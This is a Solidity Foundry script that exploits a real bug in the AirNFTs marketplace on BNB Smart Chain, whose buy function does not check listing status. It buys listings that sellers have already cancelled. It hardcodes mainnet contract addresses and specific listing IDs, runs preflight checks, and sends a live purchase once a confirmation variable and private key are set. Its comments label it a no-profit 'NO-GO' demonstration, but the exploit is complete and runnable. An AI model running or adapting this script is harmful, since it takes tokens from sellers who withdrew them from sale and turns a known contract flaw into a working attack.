// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IAirNFTsV2 {
    function inventories(uint256 listingId) external view returns (
        address seller, uint256 price, uint256 status, address nft, uint256 tokenId, uint256 f5, uint256 f6
    );
    function buy(uint256 listingId) external payable;
}

interface IERC721 {
    function ownerOf(uint256 tokenId) external view returns (address);
    function isApprovedForAll(address owner, address operator) external view returns (bool);
}

/// @notice EX-302 AirNFTs cancelled-listing fill demonstration. VERDICT NO-GO.
/// Dry-run by default. No transaction is sent unless CONFIRM_BROADCAST=
/// YES_I_UNDERSTAND_EX302_NO_GO and PRIVATE_KEY are both present in env.
/// The bug is real (status is never checked in buy), but the acquired NFT has no
/// observable bid/exit; the seller's "active ask" is not cash. Do not expect profit.
contract AirNFTsCancelledListingDemo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant MARKET = 0x1EafA94080dc90DBf604F5f88284EAaa77A45216;
    address constant LEGACY_NFT = 0xF5db804101d8600c26598A1Ba465166c33CdAA4b;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX302_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 56, "ABORT: wrong chain id (want BSC 56)");
        require(MARKET.code.length == 6423, "ABORT: market bytecode size changed");
        require(LEGACY_NFT.code.length == 15564, "ABORT: legacy NFT bytecode size changed");

        uint256 listingId = vm.envOr("LISTING_ID", uint256(816));
        require(listingId == 63 || listingId == 816 || listingId == 2264, "ABORT: demo listing id not whitelisted");
        (address seller, uint256 price, uint256 status, address nft, uint256 tokenId,,) =
            IAirNFTsV2(MARKET).inventories(listingId);
        require(status == 3, "ABORT: listing is not cancelled (status != 3)");
        require(nft == LEGACY_NFT, "ABORT: unexpected NFT contract");
        require(IERC721(nft).ownerOf(tokenId) == seller, "ABORT: seller no longer owns token");
        require(IERC721(nft).isApprovedForAll(seller, MARKET), "ABORT: seller approval revoked");
        require(price <= 0.031 ether, "ABORT: stale price above 0.031 BNB demo cap");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;

        if (!armed) {
            _log("DRY_RUN: preflight OK. Cancelled listing is fillable (status=3, owner=seller, approved).");
            _log("VERDICT NO-GO: no observable bid / realizable exit; purchase price exceeds on-chain floor ask.");
            _log("Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX302_NO_GO and PRIVATE_KEY only to broadcast the demo.");
            return;
        }

        uint256 minOut = vm.envOr("MIN_OUT_WEI", uint256(0));
        require(minOut == 0, "ABORT: no resale leg exists; MIN_OUT must be 0 for this demo");
        vm.startBroadcast(pk);
        IAirNFTsV2(MARKET).buy{value: price}(listingId);
        vm.stopBroadcast();
        _log("BROADCASTED NO-GO demo: bought cancelled listing; NFT has no observable cash exit.");
    }
}
